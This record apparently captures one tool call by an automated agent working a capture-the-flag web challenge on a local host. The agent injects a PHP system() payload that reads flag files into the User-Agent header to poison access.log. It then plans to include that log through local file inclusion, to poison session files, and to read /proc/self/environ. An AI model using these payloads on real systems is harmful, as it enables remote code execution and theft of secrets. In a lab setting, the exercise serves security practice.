# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 注入system命令到UA以污染access.log","directly_call_identifier":"ua_poison_system_cmd","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"User-Agent: \u003c?php system('cat /flag*'); ?\u003e","method":"GET","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32794/index.php"},"next_movements":[{"content":"发送UA含system命令的请求污染日志","id":"log_poison_ua_system","op":"add"},{"content":"通过LFI包含access.log检查命令执行结果","id":"lfi_include_access_log","op":"add"},{"content":"Cookie污染+会话文件包含测试","id":"session_file_inclusion","op":"add"},{"content":"包含/proc/self/environ检查环境变量泄露","id":"proc_self_environ_test","op":"add"}]}
```

